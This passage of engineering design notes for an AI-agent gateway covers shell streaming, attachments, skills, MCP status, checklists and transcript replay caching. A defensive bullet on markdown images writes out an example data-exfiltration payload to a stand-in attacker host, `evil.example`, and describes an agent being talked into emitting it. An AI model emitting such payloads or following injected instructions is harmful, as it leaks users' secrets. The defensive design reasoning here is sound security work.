- **The scrollback is gapless by construction.** `registry.attach` adds a buffering proxy sink
  *before* it reads the artifact replay and flips it live after, so bytes written during the read
  are queued and appended rather than lost between the history and the live stream. A failed replay
  removes that proxy before it throws; leaving it in place left a buffer growing until the shell
  ended.
- **The session event stream has a backpressure bound too.** Past `SESSION_SOCKET_BUFFERED_MAX`
  (16 MiB of `ws.bufferedAmount`) a live event closes the socket with code 1013
  (`SESSION_SOCKET_BACKPRESSURE_CODE`, reason `backpressure`) instead of queueing more; the client
  reconnects with `afterSeq` as it does after any drop, and the close frame goes out behind the
  buffered data, so each reconnect makes progress. The replay is exempt: it is bounded by the log,
  and capping it would refuse every attach to a long session.
- **Backpressure is retriable, and is not the shell ending.** `SHELL_SOCKET_BUFFERED_MAX` is 4 MiB
  of `ws.bufferedAmount`; crossing it sends `shell_detached { reason: 'backpressure' }` and
  detaches. The whole socket's backlog counts, transcript frames included, so attaching while a big
  `afterSeq=0` replay is still draining can trip it with nothing to do with the shell. The fix is to
  re-attach. Rendering it as "the command exited" is wrong twice: the process is still running, and
  the reader is told to stop waiting for it.
- **`shell_detached` only ever reports a transition.** Attaching to an already-exited shell sends
  one `shell_attached` with `status: 'exited'`, its scrollback, and no detach frame ever after,
  because there is nothing to detach from. No detach frame is sent for a client-initiated
  `shell_detach`, for an attachment replaced by a re-attach, or for a socket close: in all three the
  client already knows.
- **`shell_attached.cols/rows` are the record's after clamping**, not what the client asked for
  (`clampSize`, `SHELL_MIN/MAX_COLS/ROWS`). Last attach wins and the record follows it, so two
  clients on one shell share one size and the second one to attach sets it. For an exited shell they
  are the size it ran at, which is what the scrollback was laid out against, so `resize` updates the
  record only while a child is alive (`services/shells.ts`); that is deliberate, not a missed
  assignment. A shell spawns at `SHELL_COLS` x `SHELL_ROWS`, never at the invoking view's width: an
  agent's or a job's shell has no view, a view's width would leak client geometry into the artifact
  and the model's text, and a resize cannot reflow scrollback already emitted.
- **The web URL round trip must carry `subagent`/`sn` through unchanged.** The sub-agent branch
  withdraws with `search: {}`, and copying that for the shell branch drops them, which flips
  `openSubagent.nonce` to `undefined`; `useSubagentFrame` keys on the nonce alone, so that fires
  `leaveSubagent`, which reports, which navigates, which drops `shell` - a two-frame ping-pong
  between the two frames with the reader in neither.

## Message attachments (`/v1/sessions/:id/attachments`)

- **The bytes never ride the protocol.** A session's event log is an unbounded in-memory array
  replayed to every attaching client and captured verbatim into parking snapshots; base64-inlining
  a photo into `user_message` would be paid for on every attach, forever. An attachment is uploaded
  first, the command names it by id, and what lands in the log is a `MessageAttachment` reference.
  `SessionRunner.sendMessage` builds the content blocks from the bytes and emits the refs. Never
  put `data` on a `SessionEvent`. Shell output is the second store that follows this rule: the
  artifact is on disk and the row names it.
- **The attachment store is in-memory, so a restart outlives it.** The `MessageAttachment`
  reference survives in the log, but `GET {basePath}/sessions/:id/attachments/:attachmentId` 404s
  afterwards: a message can outlive the bytes it names.
- **An unknown attachment id fails the whole command**, rather than sending the message without it:
  a message that quietly lost its picture reads as the model ignoring it.
- **Only three shapes reach a model; the fourth is refused at the door.** Images (jpeg/png/gif/webp)
  become image blocks, PDFs become document blocks, anything textual is inlined in a
  `<attachment name=... type=...>` envelope, everything else is a 415 at upload. `pnpm smoke:media`
  verifies the server *builds* the blocks against a fake `queryFn`, never that the real CLI accepts
  them on streamed input.
- **`image/heic` is not on that list, and it is what an iPhone shoots.** Transcoding is the client's
  job (`AttachmentNormalizer` in iOS), which also downscales to 1568px, roughly a vision model's
  own resize target. The browser composer downscales too, to the same longest edge
  (`useAttachments`' `prepare`), re-encoding as JPEG at 0.85. The constant is spelled once per
  client with nothing shared (`MAX_IMAGE_EDGE`, `ComposerAttachments.maxImageEdge`); tune one and
  you've broken a pair. GIFs are exempt (a redraw keeps one frame of an animation); anything the
  browser cannot decode is uploaded as-is so the gateway answers with its own 415.
- **The store is memory, for the session's lifetime, exactly like `/files`.** An attachment 404s
  after a restart; the message is unaffected since the model saw the bytes at send time.
- **A text attachment's name is put in front of the model.** `safeName` strips path separators,
  control characters and the envelope's own `<`/`"` delimiters: it is client-supplied text crossing
  into both a response header and a prompt.

## Produced files (`/v1/sessions/:id/produced`)

- **This route has no roots and no byte cap, and that is a different claim from `/fs/*`, not a
  relaxation of it.** `/fs/*` gates paths the agent may have authored, hence a root allowlist and
  realpath containment. A `file_produced` event is authored by the runner about a file the engine
  itself just wrote, and the store is built from nothing else: the allowlist is "the exact paths
  this session's own runner announced." The byte cap is absent because a generated PNG is routinely
  1-2 MB and `/fs/read`'s 1 MiB default refused the common case.
- **Only files the engine *wrote*. Never files the agent *read*.** Codex's `imageGeneration`
  reports a `savedPath` its own tool created, a produced file. `imageView` reports a path the model
  chose to look at, an agent claim about an arbitrary location; that stays on `/fs/read`. For a new
  `file_produced` emission the question is "did the engine write this," not "is this a file we'd
  like to show."
- **`fileId` is derived from the path (sha256, truncated), never minted.** Codex reports the same
  `savedPath` on the progress item and the completed one, so a derived id makes the second a no-op
  instead of a duplicate; a session rebuilt from a park re-derives the same ids, so a client's
  cached URL still resolves.
- **The store subscribes from seq 0**, the opposite of `SessionNotifier`. Replaying a permission
  request is a spurious notification; replaying a `file_produced` is how a rebuilt session
  re-learns what it already produced. Registration is idempotent, so replay is free.
- **The path is re-checked at serve time, not trusted from the announcement.** A file can move, be
  deleted, or become a directory between the event and the fetch: those are 404s, and the
  transcript still shows the path. Bytes are streamed; with no cap on this route, buffering would
  put the file size into the gateway's heap.
- Serving is `nosniff` + `content-disposition: attachment`, like `/files` and `/attachments`:
  model-authored bytes must never render as a document on the gateway's origin. An `<img src>` is
  unaffected, disposition does not apply to subresources.

## Skills (the `skills` event, `skillsList`)

- **A skill is not a slash command, and the protocol keeps them apart.** A command is wire syntax
  the CLI parses out of the message; a skill is a capability the model chooses from its
  description, there is no `/skillname` any engine recognises. Skills ride their own `skills` event
  and `skillsList` capability, never `capabilities.commands`. A client may list or offer them as a
  typing aid; it may not render them as command chips.
- **The native apps have caught up on both halves, in the Rust core.** Skills complete on `/`
  there too (`crates/core/src/vm/composer_tokens.rs` `Completion::update` merges them and the pick
  still inserts codex's `$name` or the skill's opener), and `scan` takes `skills` and `sessions`
  allowlists (`TokenNames`), so a draft's `$name`/`#Name` styles the way it does on the web. `$` is
  no longer a trigger anywhere.
- **Skills complete on `/`, alongside commands**, in one ranked list built by `mergeComposerRows`
  in `packages/ui/src/components/agent/composer-commands.ts` from three sources: engine commands,
  host client commands, and skills. They used to complete on codex's own `$` convention, dropped
  because it made the composer engine-dependent.
- **The merge is one list but not one behaviour, and the row must say which before it is picked.**
  An engine command resolves to a chip (the CLI really parses `/name` out of a message); a skill
  resolves to a `$name` chip followed by its default prompt as editable text; a client command
  resolves to a chip and is intercepted at send (`requiresArgs` rows to `/name ` text instead).
  Skills carry a `Sparkles` icon and `Skill ·` prefix, client commands a `SlidersHorizontal` icon.
  The vendored prompt-area's `TriggerConfig.insertAsText` and `chipOptions` are per-suggestion,
  letting one dropdown mix chip rows, text rows, and chips that serialise with a sigil other than
  the trigger that opened the menu (`ChipSegment.sigil`, carried as `data-chip-sigil`).
- **An engine command suppresses a client command of the same name, including via its aliases.**
  Claude's real `/compact` must win over any host imitation; the same client command must still
  appear on codex, which has no engine commands at all.
- **Picking a skill inserts `$name`; it does not send.** That is codex's own mention token: its
  system prompt tells the model to use a skill the user names with `$SkillName`, and the runner
  turns every `$name` matching a listed skill into a `{ type: 'skill', name, path }` item on
  `turn/start`, which codex core expands into the SKILL.md body deterministically. `skillPrompt`
  is `$name` plus `interface.defaultPrompt` with the token taken out (a skill with no prompt is
  the bare `$name `); VS Code inserts that string, the web composer inserts the chip form of it.
  The runner re-resolves mentions right before `turn/start`, because the first turn's input is
  built before the connection's own `skills/list` has answered.
- **`$name` is styled in a sent codex message, but only for a listed skill.** `scanPromptTokens`
  takes the session's skill names (`Transcript` provides them from `state.skills`), so `$10` is
  never a badge and a session with no skills never badges. `#Name` is gated the same way, on the
  folded peer slugs (`SessionNamesProvider`), so `#ff0000` and `#1` never badge either. The
  native composer mirrors both through the core `Composer`'s `TokenNames`.
- **Codex has skills and no commands; Claude has commands and no listable skills.** Claude's CLI
  reports skill names on `system_init` and nothing else (no descriptions, scope, or suggested
  prompt), not enough to fill a picker honestly, so `skillsList` is false there. The SDK's
  `supportedCommands()` documents itself entirely in terms of skills, so claude's skills already
  arrive inside `capabilities.commands` and submit as `/name`. Do not add a second claude skills
  source.
- **Claude pushes `system`/`commands_changed` mid-session** when skills are discovered; the SDK
  instructs clients to replace their cached list, and `SessionRunner` re-emits `capabilities` with
  the cached models. A push arriving before the first fetch resolves is ignored, since
  `supportedCommands()` tracks the latest push regardless. `capabilities` is deliberately not in
  `replayCoalesceKey`, its reducer case is not a plain replace (`defaultModel` falls back to the
  previous value).
- **Clients gate the skills affordance on the `skills` event having arrived** (`state.skills`
  defined), never on `capabilities.skillsList` alone: the flag says the engine can answer, the list
  says it has, and the list is always asynchronous to the capability.
- **A promptless session lists skills over a throwaway connection.** A codex session otherwise
  spawns nothing until it has work, so `CodexRunner.start()` spawns a child, asks `skills/list`,
  and closes it rather than parking a real process behind every unstarted session. Skipped when a
  prompt or resume means a connection is coming anyway (one connection, not two); the session's
  real connection re-lists on arrival, and the fingerprint compare makes that a no-op.
- **`skills/list` must be given `cwds` explicitly: the empty case is a trap.** The schema documents
  it as defaulting to "the current session working directory," which reads like the thread's.
  Measured against 0.146.0: with no `cwds`, even after a `thread/start` carrying the session's cwd,
  the response comes back keyed to the app-server child's own process directory and reports no
  repo-scoped skills at all.
- **Repo skills live at `<cwd>/.codex/skills/<name>/SKILL.md`** and come back with `scope: 'repo'`.
  `interface` (and so `defaultPrompt`) is a plugin concept, read from a `.codex-plugin/plugin.json`
  manifest, not from anything beside a `SKILL.md`. A `SKILL.json` next to a `SKILL.md` is ignored
  outright, so every hand-written skill takes the clients' own fallback opener.
- **`skills/changed` carries no payload: it is an invalidation signal.** The runner re-runs
  `skills/list` and republishes only when the result differs (a fingerprint compare); the watcher
  fires per touched file, and concurrent refreshes coalesce onto one in-flight request.
- Everything about the listing is best-effort: a binary too old to know the method, a broken
  manifest, a child that died mid-call, none fails a session, the panel just never appears.

## MCP status (`/v1/sessions/:id/mcp`)

- **`mcpStatusInfo` drops `env` and `headers`, and must keep doing so.** The SDK's
  `McpServerStatus.config` carries a stdio server's environment and an HTTP server's headers
  verbatim, routinely API tokens; this route must never become a way to read the operator's
  credentials off their own machine. `args` is forwarded (the operator's own client shows it), so
  keep secrets out of argv, not out of this response. A server test asserts both omissions.
- **Claude gets its MCP servers over stdin, not argv (`mcpServersDelivery: 'initialize'`).** Set at
  both `query()` sites (the runner and the `supportedModels` probe) so a stdio server's `env` and an
  HTTP server's `headers` never land in `--mcp-config` where `ps` shows them. The cost: a host-set
  `pathToClaudeCodeExecutable` older than the SDK's bundled Claude Code exits at startup or has its
  session ended with an error naming the option; `extraOptions: { mcpServersDelivery: 'argv' }` is
  the escape hatch.
- **Tool parameters are engine-dependent, and both halves must be said.** The Agent SDK's status
  payload names and describes each tool with no input schema; codex's `mcpServerStatus/list`
  returns the full JSON Schema per tool. `McpServerToolInfo.inputSchema` is optional; the "not
  available" copy is conditional, not universal.
- **Listing and acting are separate capabilities.** `mcpStatus` says the engine can list;
  `mcpServerActions` says it can reconnect/enable/disable one server. Codex has the first and not
  the second: its only lever is `config/mcpServer/reload`, which refreshes every thread of the child
  (one session per child, so in practice that session; it backs codex's `mcp_reload`), and
  enable/disable would mean writing the operator's `config.toml`, a different act from Claude's
  session-scoped switch.
- **The route 501s a POST the runner cannot serve, and that check is load-bearing.** `handleMcp`
  dispatches through `runner.reconnectMcpServer?.(...)`, optional chaining, so a missing method
  would otherwise no-op and answer 200 with the unchanged list, a button reporting success having
  done nothing.
- **Codex answers MCP status before the session has connected, over a throwaway child**, same
  device as the skill list: the session spawns nothing until it has work, and a panel reading "No
  MCP servers configured" until the first turn states something false. `mcpServerStatus/list`
  blocks until the servers are enumerated (measured: complete on the first call, ~2s from spawn).
  The dialog stops falling through to its empty state when the request failed: a 501 gives no
  standing to claim nothing is configured.
- **Codex's list response carries no status at all.** Which servers exist and what they expose
  comes from `mcpServerStatus/list`; whether one is up arrives separately on
  `mcpServer/startupStatus/updated`, which `CodexRunner` accumulates and merges in. Those
  notifications only fire for servers that come up while attached; a server already running sends
  none. So tools imply connected: a server with neither a notification nor tools stays `pending`,
  genuinely ambiguous between not started and disabled in config. `authStatus: 'notLoggedIn'` beats
  a missing notification and maps to `needs-auth`.
- **A failed server stays failed until something reconnects it.** The CLI dials each server once
  at start; one that was down then (Shuttle started later) is `failed` for the life of that engine.
  Two things heal it on Claude: `mcp_reconnect` (the agent's own tool; no argument = every `failed`
  server, a name = that one in any state), and `SessionRunner` itself, which on a plain send to an
  awake engine reads the status and reconnects every `failed` server, fire-and-forget and at most
  once per `MCP_HEAL_INTERVAL_MS`, so the reconnected tools may arrive one step into the turn.
  `needs-auth` waits on the human and `disabled` was a choice: neither is healed unasked. A woken
  engine dials everything afresh, so a wake skips the heal. Codex is not offered `mcp_reconnect`
  (no per-server reconnect); its `mcp_reload` heals instead (below).
- **A newly configured server needs an engine restart, and `mcp_reload` is one that is never a sleep.**
  The CLI reads its MCP settings once per process; `setMcpServers` only manages servers passed by
  the SDK, so `claude mcp add` mid-session reaches nothing live. `mcp_reload` marks the runner and,
  on the first settled event that finds it idle and passing `#sleepRefusal` (no queued input, no
  running subagent or background task, no pending approval, no compaction), `#reloadEngine` runs the
  same teardown as `sleep()` (`#stopEngine`) and resumes at once through `#runAwake`, without
  `engine_sleep` or a `starting` status: the card never shows asleep, and the next message lands in
  a CLI that already dialed the new servers. A refused attempt waits for the next settled event;
  a real sleep clears the mark (the wake reads the settings anyway). The new tools never reach the
  turn that asked, which is why the tool tells the agent to end it.
- **Codex's `mcp_reload` is live and awaited, mid-turn.** `CodexRunner` sends
  `config/mcpServer/reload` (no params) on the session's connection from inside the dynamic tool
  call and answers with the servers' states. Paid smoke on 0.166.0: no deadlock with the call still
  open, a server that was down at start comes back, the `thread/start` `config.mcp_servers`
  override survives the reload, and the model calls the healed tool on its next step in the same
  turn. A server with no `approval_mode` then asks a `CodexMcpElicitation` per call, as any codex
  MCP tool does: a smoke that never answers it hangs at `awaiting_approval`, not in the reload.
- **The three actions are session-scoped where they exist.** `reconnect`/`enable`/`disable` go to
  the running CLI; nothing is written to a `.mcp.json`. The iOS screen's footer says this.

## Checklist (the `checklist` event, `SessionInfo.checklist`)

- **`checklist` is the engine's list; `tasks` is the product concept, and they are deliberately
  different words.** The field carries only what the engine itself wrote (Claude's `TodoWrite` or
  its `TaskCreate`/`TaskUpdate` successors, codex's `turn/plan/updated`); clients draw `sessionTasks(info)`, that list unified with the
  untyped `Task` spawns `isAgentRecord` rejects. Naming the field `tasks` invites
  `info.tasks !== sessionTasks(info)` bugs; the pairing mirrors `subagents`/`sessionSteps`.
- **The `TaskCreate`/`TaskUpdate` half is incremental, and the id is minted in the result.** The
  current CLI replaced `TodoWrite` with `TaskCreate` / `TaskUpdate` / `TaskGet` / `TaskList`;
  `TaskCreate`'s input carries no id, the id comes back as `Task #N created successfully: ...` in the
  tool_result text, and `TaskUpdate` is `{taskId, status?, subject?, activeForm?}` with `deleted` as
  a status. `TaskChecklist` (`core/src/lib/checklist.ts`) holds a create pending until its result
  names the id, applies updates only to tasks it has seen created, and reads the id from the result
  *text* so the resume backfill (which carries no `tool_use_result`) rebuilds the same list. The
  SDK's `task_started`/`task_updated` system messages are background tasks (agents, bash), not this
  list; `task_subject` exists only on hook inputs. A `TodoWrite` from the same session resets the
  task fold: the whole-list vocabulary wins whenever it appears.
- **It is a fold of the event log, not a tracker.** `EventLog` folds it beside `activityCount`,
  `proseCount` and `contextUsage`; all three runners' `info()` read `this.#log.checklist`. The event
  serves the attached transcript, the `SessionInfo` field serves polled list surfaces. `restore()`
  must reset `#checklist` along with the other three counters before re-folding.
- **The emit must follow the subscriber fan-out, never come from inside `SubagentTracker.observe`.**
  An emit from the observer appends seq n+1 and delivers it before seq n reaches subscribers, and
  every reducer's `seq <= lastSeq` dedupe silently drops the `assistant_message` that carried the
  tool call. A core test pins that the `checklist` event's seq is strictly greater than the message
  that produced it. Recursion is one level: `checklistFromBody` of a `checklist` body is `undefined`.
- **Changed-only emission is compared against the log's own fold, not a private fingerprint.** A
  `TodoWrite` rewriting an unchanged list emits nothing; because the comparison reads the fold, a
  `/clear` automatically re-arms emission for an identical post-reset list.
- **A well-formed empty `todos: []` is a clear; only malformed input is `undefined`.** `todoPreview`
  has its own empty-list guard so the renderer can still show the generic tool preview for an empty
  list while core hears "the plan is gone."
- **Nothing sweeps it at a turn boundary.** The list survives `turn_result` and
  `status_changed(idle)`; the next write wins. `sessionState` does not read the checklist, so a
  standing list cannot make a session look busy.
- **`conversation_reset` clears it, with no explicit empty event**, the `contextUsage` pattern. Both
  reducers clear on the same arm, so replay ordering is correct without one.
- **`replayCoalesceKey` is the constant `'checklist'`**, because every write is the whole list and
  last-write-wins is the fold. `transcriptActivity`/`transcriptProse` are 0 (engine housekeeping
  must never move the unread badge); `transcriptContent` is false (it replays across a `/clear`).
- **Only the root thread's list counts.** A nested `assistant_message`
  (`parentToolUseId != null`) is a sub-agent's own checklist and is ignored. On codex the equivalent
  guard was missing: `turn/plan/updated` was not in `THREAD_SCOPED_NOTIFICATIONS`, so a sub-agent's
  plan was published as the root's; harmless only because the old `codex.todo_list` `sdk_event` had
  zero consumers repo-wide.
- **A codex session that wakes from dormancy reports no checklist until its next plan update.**
  Thread history carries no plan notifications to rebuild from; the app-server's `plan` ThreadItem
  is proposed-plan prose, not the step list. Claude rebuilds from its resume backfill.
- **The parked record's copy is a snapshot**, the same guarantee `subagents` has. It rides
  `ParkedSessionRecord.info`, rewritten on `system_init`, every non-park `status_changed` and
  `conversation_reset`, lagging at most one turn. It is a fold and must never be copied into
  `config`/`meta`.
- **`SessionInfo` alone cannot serve an attached session's status bar.** `packages/react` seeds
  `state.session` at attach and never re-seeds it, so anything inside a session that wants its
  tasks must read `state.checklist` (live) for the checklist half and whatever `subagents`
  snapshot the host supplies for the spawns. The list cards read both off the polled `SessionInfo`.

## Tool titles (the `tool_titles` event)

- **A transcript row's label is a resolution, not a field.** `TranscriptItem` carries the wire name
  only; the title is looked up at render time through `toolTitle(name, state.toolTitles)`. Baking a
  title onto the item would put display text inside the identity the terminal variant folds runs by
  (`foldsTogether`, `runSummary`, `replayCoalesceKey`), which must stay the wire name.
- **The event carries only what a client cannot derive.** Host-declared titles
  (`HostToolDefinition.title`) and MCP-declared ones. Capability tools (`fs_write`, `eval_script`,
  `web_fetch`, ...) and the synthetic Codex names resolve client-side from `BUILTIN_TOOL_TITLES`, no
  bytes, works in replay. It is deliberately not in `replayCoalesceKey`: the reducer merges each
  event into what it already holds, and coalescing would keep only the last, a disagreement between
  live and replayed state the moment a session has two producers.
- **An engine's own tool names are deliberately untitled.** `Bash`, `Read`, `Task` are the CLI's
  published vocabulary; retitling them would rename the thing rather than explain it. The table
  covers only names we or the sandbox invented.
- **Never derive a title from the wire name.** `atomic__AppContext` -> "App Context" is worse than
  the wire name because it looks authored. No title means the wire name renders, unchanged.
- **A title is untrusted display text.** It arrives from a remote MCP server, so
  `sanitizeToolTitle` flattens it to one line, drops control characters, clamps it, and refuses a
  title that only restates the name. It is a label, never an identifier: the permission prompt keeps
  its own SDK-supplied `title`/`displayName`, and the wire name stays reachable in the transcript.
- **Only the provider engine recovers MCP titles reliably.** `@ai-sdk/mcp`'s `tools()` builds the AI
  SDK `ToolSet` and drops everything MCP-specific with it, so `connectMcpTools` also calls
  `listTools()` and joins by name, which is also where the annotation hints come from. The Agent
  SDK's `McpServerStatus` tool type stops at the three hints and has no title at all, so the claude
  engine probes for one and reports it only when the CLI happens to forward it.

## Attach replay (the hold, the cache, the five filters)

- **Only a fresh attach (`replayingFrom === 0`) yields a hold target; the reconnect's `undefined` is
  load-bearing.** A reconnect replays into a transcript the reader is already looking at, and
  blanking it mid-turn would be worse than the flicker the hold fixes. `useClaudeSession` sets the
  target unconditionally on every `attached` frame, so a reconnect's `undefined` also releases a
  hold whose replay a socket drop cut short. Guarding that set with "only when defined" silently
  re-creates the blank window.

- **A dormant wake's `attached` waits for the backfill.** The rebuilt runner reads the engine's
  history asynchronously after `start()`, so an `attached` sent at once announced `lastSeq: 0`:
  no hold target, no one-pass fold, and the whole history streamed in visibly. `upgradeSession`
  awaits `Runner.backfilled()` (claude and codex resolve it when the history read ends, at once
  when there is none) before the upgrade, capped at `RESTORE_WAIT_MS` (10 s). Never wait on
  `status !== 'starting'` instead: a fresh claude session with a prompt, and one waking from
  engine sleep, sit in `starting` until the CLI's `system_init`, seconds later.

Five filters sit on the replay/live path, and compose. Keep them distinct:

1. **Drop-below-reset**: `subscribe()` skips transcript content strictly below the latest
   `conversation_reset`.
2. **Drop-below-afterSeq**: skips events at or below `afterSeq`.
3. **Coalesce** (opt-in, `coalesceReplay` -> `replayCoalesceKey` -> `staleReplaySeqs`): skips state
   readings superseded later in the same replay. Sound only for a last-write-wins consumer;
   `parking.ts` subscribes from seq 0 and branches on `status_changed`, so a global default would
   silently skip a park side effect. The WS attach in `server.ts` is the one caller.
4. **Truncate results** (`truncateResults`, replay-path only): a `tool_result` block over
   `TOOL_RESULT_HEAD_CHARS` (8,000) is delivered as its head with `truncated`/`total_chars` set; the
   rest is one `GET /sessions/:id/events/:seq/result?toolUseId=` away. `replaySlice` copies, the
   stored log is never mutated. Opt-in from the rendering unit only (`useClaudeSession`, iOS's own
   attach), since a caller that asked for heads without knowing how to fetch them back would show
   one as the whole result. The head is chosen against the clients' own display budgets (~400
   collapsed, 2,000 open), so un-pressed states are byte-identical to an untruncated attach
   (`packages/ui/test/result-budget.test.ts`). The highest-seq event is exempt from dropping but not
   from truncation; the marker outlives the clip (affordance is `clipped || truncated`, never
   `hidden > 0`).
5. **Image refs** (`imageRefs`): a `tool_result`'s base64 `image` parts are delivered as `image_ref`
   addresses (`media_type`, decoded `bytes`, `part_index`); bytes come back from filter 4's own
   route, with `?part=N`. The only filter that also applies to the LIVE path (`SubscriberSet`,
   `packages/core/src/lib/subscribers.ts`, the single place that resolves which filters reach live
   events). Measured: 91% of tool-result payload across 214 local sessions is base64 no client
   rendered, a real attach falls 4,548 KB -> 1,275 KB. A new part type, never a hollowed-out `image`
   (an image with no bytes is not a smaller image, and an unfamiliar type falls through every fold
   safely). Targets `image` with a base64 source, never "non-text" (the corpus's only other
   non-text part, `tool_reference`, totals 122 KB). `part_index` is stamped from the stored array,
   not the delivered position, since `headOf` drops non-text parts while building a head, refs are
   applied before truncation, and `headOf` keeps an `image_ref`. Its own flag, because the family's
   additive-on-this-protocol argument rests on "a client that never asked cannot receive one," which
   a flag whose meaning grew after shipping would destroy. On the live path, bytes have only two
   worse fates than an address: discarded, they cost 335 KB median per attached watcher for
   nothing; kept, they need a second decode-from-event render path that pins base64 inside
   `TranscriptState`, which the transcript LRU then retains across session switches.

- **The client end of an image ref is a bounded, promise-keyed cache, and eviction must revoke.**
  `useToolResultImages` caches the pending promise per address, not the resolved URL, since a
  transcript row re-renders on every streamed delta. The key is the whole address
  (`sessionId:seq:toolUseId:partIndex`): a dormant wake restarts the seqs, and a cached address that
  outlived its log must miss rather than serve another call's pixels. Budget is **64 MB of decoded
  bytes** (`CACHE_BUDGET_BYTES`), around 190 images at the corpus's 335 KB median. `evict` drops
  oldest-first (`Map` insertion order, a hit re-inserts) and must `URL.revokeObjectURL` as it goes:
  an object URL pins its blob until revoked, so freeing only the `Map` entry frees nothing. Opposite
  of `useProjectIcons`, which never revokes because its URLs *are* the cache. Loading is deferred
  `MOUNT_SETTLE_MS` (150ms) after a row mounts, with no `IntersectionObserver` beside it (the
  transcript is virtualized, a mounted row is already within an overscan of the viewport). A started
  load runs to completion; an aborted fetch re-pays the whole image on the return visit.
- **A markdown image with a host path must be shielded from Streamdown before it can render.**
  Streamdown's sanitize drops `file:` sources and its harden step blocks relative ones and re-roots
  `./x.png` to `/x.png`, so `shieldLocalImages` (`markdown-image.tsx`) runs first and rewrites every
  non-web `src` onto the reserved `https://local-image.invalid/` host; `MarkdownImage` decodes it,
  resolves it against the session cwd with `parseFileLink`, and loads it through the same host-image
  loader codex's generated images use. So it reaches only what `hostFiles` serves: a path outside the
  roots draws `image unavailable`, never a fetch against the page origin. `data:` images stay dropped
  by sanitize, as before. Both markdown renderers must pass `MARKDOWN_REHYPE_PLUGINS`: one that keeps
  Streamdown's defaults silently loses every local image.
- **A remote markdown image is never loaded, only linked.** An `<img>` fetches the moment it renders,
  so markdown an agent was talked into writing (`![](https://evil.example/?d=<secret>)`) would
  exfiltrate with zero clicks. `MarkdownImage` renders any `http(s)` source other than the shielded
  local host as a link reading `remote image, not loaded`, opened in a new tab on the user's click;
  the dashboard's CSP and the extension's `img-src` would refuse the load anyway, and the link is the
  honest rendering of that. Streamdown's harden step still allows every prefix: the component, not
  the prefix list, is the gate, so an override of `img` in either renderer must keep going through
  `MarkdownImage`.
- **The image viewer borrows the loader's URL; it never owns one.** `ImageViewerProvider` holds only
  `{src, name}`, and the src is an object URL `useToolResultImages` may revoke on eviction while the
  viewer is open. The decoded picture survives that; its Download link does not. At a 64 MB budget
  this takes a very long session, so it is accepted rather than pinned.
- **`truncateResults` cuts text, and text is not where the bytes are, measured.** A truncating
  attach on the reference session came out at 3,092 KB against 3,101 KB untruncated: 0.3%. Of 176
  `tool_result` blocks, only four held more than 8,000 characters of text (8 KB between them); the
  giant frames were base64 image parts, which `truncateResultBlocks` deliberately does not touch
  since slicing one corrupts it. Across local session logs: 44 MB of tool-result text against 458 MB
  of base64, two thirds produced by `Read` (an agent looking at a PNG) rather than a browser tool.
  Do not restate an "N% of an attach" figure that measured `JSON.stringify(content).length`, which
  counts base64 as text.
- **A stale `sourceSeq` must be refused, not guessed.** The fetch route requires `toolUseId` and
  verifies it against the block it found. A woken dormant session has a fresh log with fresh seqs,
  so a cached seq can name a different event entirely. 404 means "re-attach"; `loadFullResult`
  answers `false` rather than throwing, since the caller is a press on a row with nowhere for an
  exception to go.
- **Coalescing must never drop the highest-seq event, and cannot by construction**: the
  globally-last event is by definition the last of its own key. `useClaudeSession`'s replay hold
  waits for `state.lastSeq` to reach the attach frame's `session.lastSeq`, so a coalescer that
  swallowed the final event would hang the panel blank forever. If extending `replayCoalesceKey`,
  the property to keep is that folding the full log and the coalesced log through `applyEvent`
  yields identical state (`packages/react/test/replay-coalesce.test.ts`). Three kinds look eligible
  and are not: `capabilities` (`defaultModel ?? base.defaultModel` is a fallback merge),
  `model_changed` (`undefined` means "keep the last known model"), and `system_init` (the server's
  `watchAuthSource` reads the first one).
- **A cached `afterSeq` against a rebuilt log fails silently.** Attaching at `afterSeq: 500` against
  a runner whose log holds 12 events delivers nothing, so the client sits on a stale transcript with
  no error, no spinner, no reconnect. The log resets routinely: a dormant session is rebuilt with a
  brand-new runner starting at seq 0. `staleAttach` in `use-session.ts` guards on two signals:
  `frame.session.lastSeq < held.lastSeq`, and a `createdAt` mismatch (all three runners stamp
  `createdAt` at construction; `AiSdkRunner` restores it exactly when it restores the event array).
  Reachable even before any cache existed: a `SessionHandle` reconnect after a gateway restart
  re-attaches with its own advanced `#lastSeq` and freezes the same way.
- **The native apps keep the same cache in the Rust core.** `crates/ffi` holds the last 16 closed sessions'
  `TranscriptSnapshot`s (reduced state, seq index), keyed by the host's `cache_key` (gateway and session id; none for
  a past conversation or a fixture). Hosts call `Session.park()` on close (Kotlin drops the object only at GC);
  `Drop` is the fallback. A `Session` built with a cached key runs `LiveSession::resume`: the snapshot draws at once,
  the socket opens at its `last_seq`, and the first attach still runs `stale` (last seq, epoch, createdAt), so a cut
  or a dormant wake (both bump `epoch`) falls back to a replay from zero. A resume, unlike a reconnect, holds its
  catch-up like a fresh attach (`resumed` flag), and shows progress target 0 (an indeterminate bar) until the attach
  says how far the log goes. Measured on 5G + tailscale (100th session): a 2 MB replay took 13 s, the phone itself
  0.16 s of it; a cached reopen is ~0.3 s. A snapshot of a 1.2-1.6 MB replay holds 0.8-1.1 MB of heap.
- **The cache also lives on disk** once the host calls `set_transcript_store(dir, build)` at launch (iOS
  `TranscriptStore.start()` into Caches, Android `MainActivity` into `cacheDir`): `crates/ffi/src/transcripts.rs`
  writes every kept snapshot on one writer thread (`.partial` then rename, newest 16 files kept) and a memory miss
  reads the file. A file is dropped unless its `SNAPSHOT_FORMAT`, `build` and key all match: **bump
  `SNAPSHOT_FORMAT` (`controller/live.rs`) whenever `TranscriptState`, the item types or what they mean change.**
  The host's `build` carries the install time (iOS executable date, Android `lastUpdateTime`), so every install
  starts cold. `effort` / `goal` keep their `Some(None)` through `double_option_field`. A 0.9 MB file encodes in
  ~1 ms and decodes in ~1.5 ms (Mac, release).
- **The gateway's sockets negotiate `permessage-deflate`** (`perMessageDeflate: true` in `server.ts`, ws's 1 KB
  threshold, context takeover on) for first opens, where the cache cannot help: replay JSON compresses ~3x. Browsers,
  OkHttp and iOS `URLSessionWebSocketTask` all offer it; a client that does not gets plain frames. `bufferedAmount`
  (the live backpressure bound) counts bytes before compression.
- **Recovering from a stale attach has three traps.** Unhook the event listener before resyncing (a
  rebuilt log advanced past the held seq must not compose new-log events into old-log state in the
  same tick); seed the reducer back to `initialTranscriptState` (`applyEvent`'s `seq <= lastSeq`
  dedupe would otherwise swallow the fresh replay); and do not let the effect cleanup write the
  condemned state back to the cache, or the retry re-poisons what it just discarded. The retry
  attaches with `afterSeq` 0, for which `staleAttach` is false by definition, so it cannot loop.
- **The hold's placeholder must not become the next flicker.** The hold hides the transcript by
